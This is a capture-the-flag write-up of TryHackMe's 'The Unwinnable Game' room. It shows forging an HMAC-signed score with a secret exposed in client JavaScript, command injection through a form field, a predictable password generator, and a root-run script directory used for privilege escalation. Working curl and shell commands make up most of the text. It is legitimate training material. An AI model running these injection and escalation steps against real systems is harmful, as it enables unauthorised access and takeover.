# The Unwinnable Game — TryHackMe

**Platform:** TryHackMe (Advent of Cyber SQ1) · **Difficulty:** easy · **Date:** 2026-12-03

## Summary
A Flask "Cypher Creek Ransom Portal" ran a whack-a-mole game impossible to win by hand — but the score was validated client-side with an HMAC whose secret sat in the game's own JavaScript. Forging a winning score opened a "file recovery" vault whose household field was passed straight into a shell (command injection) for RCE as `relay`. From there a deterministic password-rotation script handed over the `operator` account, and a root-owned maintenance runner that executed operator-owned scripts gave full root. Five flags, one clean chain.

## Enumeration
```
nmap -sC -sV -p- -oN nmap.txt TARGET
```
- `22/tcp` OpenSSH 9.6p1 — no creds, left alone.
- `31337/tcp` Werkzeug 3.1.9 (Python 3.12.3) — "Cypher Creek Ransom Portal".

Game logic lives in the client:
```
curl -s http://TARGET:31337/static/game.js
```
```js
const SCORE_SECRET = "yeti-loves-round-numbers";
```
On game over it POSTs `{score, sig}` to `/api/score`, where `sig = HMAC_SHA256(SCORE_SECRET, str(score))`. The server trusts a score the browser signs — with a secret the browser can read.

## Foothold
Forge a winning score (anything ≥ 100 wins) and capture the session cookie the win sets:
```bash
SECRET="yeti-loves-round-numbers"; s=1000
sig=$(printf '%s' "$s" | openssl dgst -sha256 -hmac "$SECRET" | awk '{print $2}')
curl -s -i -c vault.jar -X POST http://TARGET:31337/api/score \
     -H 'Content-Type: application/json' -d "{\"score\": $s, \"sig\": \"$sig\"}"
```
Response: `{"ok":true,"won":true}` + `Set-Cookie: session=...`. Open the vault with it:
```bash
curl -s -b vault.jar http://TARGET:31337/vault
```
**Flag 1** is on the vault page. The vault's "recover a household" form POSTs `household=` to `/api/recover`; the backend `recover.sh` drops the name straight into a shell. Command injection:
```bash
curl -s -b vault.jar -X POST http://TARGET:31337/api/recover \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'household=creekside_inn; id'
```
→ `uid=1001(relay)`. RCE as **relay**; output returns in the JSON `output` field. Read the foothold flag:
```bash
--data-urlencode 'household=x; cat /home/relay/user.txt'
```

## Privilege escalation
**relay → operator.** The relay left notes to itself: a flag in `/opt/cypher-stream/flag_enum.txt`, and `/opt/cypher-stream/keygen.py` derives the operator password deterministically:
```python
ROTATION_SALT = "ransommit-cypher-2026"
def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```
Same recipe every run — run it live on the box and pipe it into `su operator`:
```bash
--data-urlencode 'household=x; PW=$(python3 /opt/cypher-stream/keygen.py); echo "$PW" | su operator -c "cat /home/operator/operator.txt"'
```

**operator → root.** A root process (`relay-maintenance-runner.py`) watches `/home/operator/maintenance/` and `/bin/bash`-executes any operator-owned file dropped there, then deletes it, within ~5s. No sudo needed. Base64 the payload to survive the nested-quote layers:
```bash
--data-urlencode 'household=x; PW=$(python3 /opt/cypher-stream/keygen.py); echo "$PW" | su operator -c "echo <B64_PAYLOAD> | base64 -d > /home/operator/maintenance/pwn.sh"'
```
Wait ~8s, then read what the runner left:
```bash
--data-urlencode 'household=x; cat /tmp/rootflag'
```
→ the root flag plus `uid=0(root)`.

## Payloads & code
Root payload dropped into the maintenance runner (decoded):
```bash
#!/bin/bash
cat /root/root.txt > /tmp/rootflag 2>&1
id >> /tmp/rootflag
chmod 644 /tmp/rootflag
```

## Flags / Answers
- Task 1 (claim the prize): `THM{REDACTED}`
- Task 2 (first foothold): `THM{REDACTED}`
- Task 3 (notes to itself): `THM{REDACTED}`
- Task 4 (same recipe every time): `THM{REDACTED}`
- Task 5 (who really runs the relay): `THM{REDACTED}`

## Lessons
- Never trust a client-side scoreboard — if the browser signs a value, the signing secret is in the browser.
- The moment a form field reaches a shell unescaped, `; id` tells you who you are; read the flag before harvesting anything.
- Deterministic "key rotation" (hostname + fixed salt) is no secret — run the generator live and you have the next user's password.
